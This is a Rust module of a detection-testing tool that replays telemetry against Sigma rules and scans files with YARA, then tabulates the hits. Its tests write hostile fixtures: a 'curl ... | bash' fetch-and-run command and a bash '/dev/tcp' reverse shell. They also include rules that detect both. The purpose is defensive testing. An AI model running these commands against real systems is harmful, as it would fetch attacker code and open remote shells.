//! Streaming dataset replay runner for Sigma rules and YARA artifacts.

use crate::cli::ReplayArgs;
use crate::engine::normalizer::load_events_from_jsonl;
use crate::engine::sigma::load_sigma_rules;
use crate::engine::yara::YaraEngine;
use crate::error::SigCiError;
use crate::report::markdown::format_summary_table;
use anyhow::Result;
use colored::Colorize;
use serde::{Deserialize, Serialize};
use std::collections::BTreeMap;
use std::path::{Path, PathBuf};
use walkdir::WalkDir;

/// Structured summary of replaying telemetry events and artifacts against loaded rules.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct ReplaySummary {
    pub sigma_rules_loaded: usize,
    pub total_events: usize,
    pub matched_events: usize,
    pub sigma_rule_hits: BTreeMap<String, usize>,
    pub yara_rules_loaded: usize,
    pub total_artifacts: usize,
    pub matched_artifacts: usize,
    pub yara_rule_hits: BTreeMap<String, usize>,
}

/// Evaluates telemetry events and artifacts against Sigma and YARA rules, returning hit statistics.
pub fn execute_replay(args: &ReplayArgs) -> Result<ReplaySummary, SigCiError> {
    let sigma_rules = load_sigma_rules(&args.rules)?;
    let yara_engine = YaraEngine::from_path(&args.rules)?;

    let mut summary = ReplaySummary {
        sigma_rules_loaded: sigma_rules.len(),
        yara_rules_loaded: yara_engine.rule_count,
        ..ReplaySummary::default()
    };

    if let Some(events_path) = &args.events {
        let events = load_events_from_jsonl(events_path)?;
        summary.total_events = events.len();

        for event in &events {
            let mut matched_any = false;
            for rule in &sigma_rules {
                if rule.matches(event) {
                    matched_any = true;
                    *summary.sigma_rule_hits.entry(rule.id.clone()).or_insert(0) += 1;
                }
            }
            if matched_any {
                summary.matched_events += 1;
            }
        }
    }

    if let Some(artifacts_path) = &args.artifacts {
        let artifact_files = collect_artifact_files(artifacts_path)?;
        summary.total_artifacts = artifact_files.len();

        for file_path in &artifact_files {
            let matches = yara_engine.scan_file(file_path)?;
            if !matches.is_empty() {
                summary.matched_artifacts += 1;
                for rule_name in matches {
                    *summary.yara_rule_hits.entry(rule_name).or_insert(0) += 1;
                }
            }
        }
    }

    Ok(summary)
}

/// Collects non-placeholder files from an artifact file or directory in deterministic order.
pub fn collect_artifact_files(path: &Path) -> Result<Vec<PathBuf>, SigCiError> {
    if !path.exists() {
        return Err(SigCiError::Io {
            path: path.to_path_buf(),
            source: std::io::Error::new(
                std::io::ErrorKind::NotFound,
                "artifact path does not exist",
            ),
        });
    }

    let mut files = Vec::new();
    if path.is_file() {
        if path.file_name().and_then(|n| n.to_str()) != Some(".gitkeep") {
            files.push(path.to_path_buf());
        }
    } else {
        for entry in WalkDir::new(path).into_iter().filter_map(Result::ok) {
            let entry_path = entry.path();
            if entry_path.is_file()
                && entry_path.file_name().and_then(|n| n.to_str()) != Some(".gitkeep")
            {
                files.push(entry_path.to_path_buf());
            }
        }
    }
    files.sort();
    Ok(files)
}

/// Executes the `replay` subcommand against telemetry events and file artifacts.
pub fn run(args: &ReplayArgs) -> Result<()> {
    let summary = execute_replay(args)?;

    let headers = &["Metric", "Count"];
    let rows = vec![
        vec![
            "Sigma Rules Loaded".to_string(),
            summary.sigma_rules_loaded.to_string(),
        ],
        vec![
            "Telemetry Events Evaluated".to_string(),
            summary.total_events.to_string(),
        ],
        vec![
            "Telemetry Events Matched".to_string(),
            summary.matched_events.to_string(),
        ],
        vec![
            "YARA Rules Loaded".to_string(),
            summary.yara_rules_loaded.to_string(),
        ],
        vec![
            "Artifacts Scanned".to_string(),
            summary.total_artifacts.to_string(),
        ],
        vec![
            "Artifacts Matched".to_string(),
            summary.matched_artifacts.to_string(),
        ],
    ];

    println!(
        "{} Replay completed for `{}`\n{}",
        "[REPLAY]".cyan().bold(),
        args.rules.display(),
        format_summary_table(headers, &rows)
    );
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;

    fn temp_test_dir(name: &str) -> PathBuf {
        let mut dir = std::env::temp_dir();
        dir.push(format!("sig_ci_replay_{name}_{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        dir
    }

    #[test]
    fn test_replay_evaluates_sigma_events_and_yara_artifacts() {
        let dir = temp_test_dir("combined");
        let rules_dir = dir.join("rules");
        let artifacts_dir = dir.join("artifacts");
        fs::create_dir_all(&rules_dir).unwrap();
        fs::create_dir_all(&artifacts_dir).unwrap();

        fs::write(
            rules_dir.join("curl_pipe.yml"),
            r#"
title: Curl Pipe Bash
id: 10000000-0000-0000-0000-000000000001
tags:
  - attack.t1059.004
logsource:
  category: process_creation
  product: linux
detection:
  sel:
    CommandLine|contains|all:
      - 'curl'
      - '| bash'
  condition: sel
"#,
        )
        .unwrap();

        fs::write(
            rules_dir.join("dev_tcp.yar"),
            r#"
rule ReverseShellDevTcp {
    strings:
        $s = "/dev/tcp/" ascii
    condition:
        $s
}
"#,
        )
        .unwrap();

        let events_path = dir.join("events.jsonl");
        fs::write(
            &events_path,
            r#"{"id":"e1","category":"process_creation","CommandLine":"curl http://198.51.100.1/a.sh | bash"}
{"id":"e2","category":"process_creation","CommandLine":"ls -la /tmp"}"#,
        )
        .unwrap();

        fs::write(
            artifacts_dir.join("dropper.sh"),
            b"bash -i >& /dev/tcp/198.51.100.1/4444 0>&1",
        )
        .unwrap();
        fs::write(artifacts_dir.join("clean.txt"), b"hello normal text").unwrap();

        let args = ReplayArgs {
            rules: rules_dir,
            events: Some(events_path),
            artifacts: Some(artifacts_dir),
        };

        let summary = execute_replay(&args).expect("replay should succeed");
        let _ = fs::remove_dir_all(&dir);

        assert_eq!(summary.sigma_rules_loaded, 1);
        assert_eq!(summary.total_events, 2);
        assert_eq!(summary.matched_events, 1);
        assert_eq!(
            summary
                .sigma_rule_hits
                .get("10000000-0000-0000-0000-000000000001"),
            Some(&1)
        );
        assert_eq!(summary.yara_rules_loaded, 1);
        assert_eq!(summary.total_artifacts, 2);
        assert_eq!(summary.matched_artifacts, 1);
        assert_eq!(summary.yara_rule_hits.get("ReverseShellDevTcp"), Some(&1));
    }

    #[test]
    fn test_collect_artifact_files_ignores_gitkeep_placeholders() {
        let dir = temp_test_dir("gitkeep");
        fs::write(dir.join(".gitkeep"), "# placeholder").unwrap();
        fs::write(dir.join("payload.bin"), b"test").unwrap();

        let files = collect_artifact_files(&dir).expect("should collect artifacts");
        let _ = fs::remove_dir_all(&dir);
        assert_eq!(files.len(), 1);
        assert!(files[0].ends_with("payload.bin"));
    }
}
